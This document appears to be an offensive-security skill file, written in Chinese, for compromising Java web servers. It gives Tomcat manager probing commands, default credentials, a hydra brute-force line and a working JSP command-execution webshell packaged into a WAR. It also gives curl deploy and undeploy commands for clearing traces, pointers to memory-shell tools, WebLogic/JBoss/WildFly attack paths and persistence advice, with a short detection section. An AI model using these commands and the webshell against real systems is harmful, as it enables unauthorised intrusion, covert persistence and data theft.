# WAR 部署与 Java 内存马

本文件是 [file-upload SKILL.md](../SKILL.md) 的 Java 栈落地细节。PHP/ASP 走 `php-payload-builder`/`upload-webshell`，Java 栈走本文件。

## 1. Tomcat manager WAR 部署

### 探测
```bash
curl -i http://t/manager/html         # 401 = 有 (需凭据); 404 = 删了
curl -i http://t/manager/text/list    # text 接口（deploy 用）
```

### 默认凭据暴力
```text
tomcat:tomcat
admin:admin
tomcat:s3cret
admin:tomcat
role1:tomcat
admin:password（manager-gui）
```
字典：`/usr/share/wordlists/` 或 hydra `hydra -L users -P pass http-get://t/manager/html`。

### WAR 生成
```bash
mkdir shell && cat > shell/x.jsp <<'EOF'
<%
String c=request.getParameter("c");
java.io.BufferedReader br=new java.io.BufferedReader(new java.io.InputStreamReader(Runtime.getRuntime().exec(c).getInputStream()));
String l;while((l=br.readLine())!=null)out.println(l);
%>
EOF
cd shell && jar -cvf ../shell.war . && cd ..
```

### 部署
```bash
curl -u tomcat:tomcat --upload-file shell.war "http://t/manager/text/deploy?path=/x&update=true"
# 访问 http://t/x/x.jsp?c=id
```

### undeploy 痕迹清理
```bash
curl -u tomcat:tomcat "http://t/manager/text/undeploy?path=/x"
```

## 2. JSP 内存马（无落盘文件）

manager 不可用但已拿到 RCE（deserialization/SSTI/SpEL）时，注入 Listener/Filter/Servlet 内存马不留文件：

### Filter 型（最隐蔽）

```java
// 通过反序列化/SSTI 的 ProcessBuilder/defineClass 注入
// 以下为概念，实际 gadget 见 ysoserial/各家工具
import javax.servlet.*;
import org.apache.catalina.core.ApplicationFilterChain;

// 注册一个 Filter 拦截所有 /* 请求，从 header 取 cmd 执行
// 见 ysomaserial-style agent / Behinder GodzillaFilter
```

完整内存马代码较长，实战用现成工具：
- **Behinder（冰蝎）**：注入自定义 Filter 内存马，流量加密
- **Godzilla（哥斯拉）**：JSP/JSPX 内存马，支持 Filter/Listener/Servlet
- **suo5**：基于内存马的 SOCKS5 隧道

### Listener 型
在 `ServletContext` 加 `requestInitialized` 监听器，每个请求执行 header 里命令。

### Valve 型（Tomcat 特有）
`org.apache.catalina.Valve`，挂钩 Pipeline。

## 3. JetBrains/JBoss/WebLogic

### WebLogic
- `/bea_wls_internal/` 部署（需 console 凭据）
- T3 反序列化 → 内存马（见 `deserialization-exploit`）
- CVE-2020-14882 console 未授权 + 命令执行

### JBoss
- `/jmx-console/` 未授权部署 WAR
- `jboss.system:service=MainDeployer` MBean

### WildFly
- `/management/` API 部署

## 4. 内存马解毒（用于检测/防御方向）

```bash
# 检测 Filter 注入
jmap -dump:format=b,file=heap.hprof <pid>   # dump 内存
# MAT / Arthas 查 ApplicationFilterChain.filterDefs 异常 Filter
# Arthas:
sc -d *Filter
# 找未在 web.xml 注册的 Filter
```

## 5. 注意

- **WAR 部署留痕**：manager 日志、webapps/ 下文件；授权 SRC 点到即止要 undeploy
- **内存马不留文件**但 JVM 重启即失效；要持久化需写计划任务/启动项（见 `remote-cmd-execution`）
- **Tomcat manager 凭据弱口令**是最快路径，先试默认再爆破
- **NPS 收口前 webshell 只是过渡**：拿到 `whoami` 立即转 NPS（见 `redis-webroot-rce` 同款铁律）
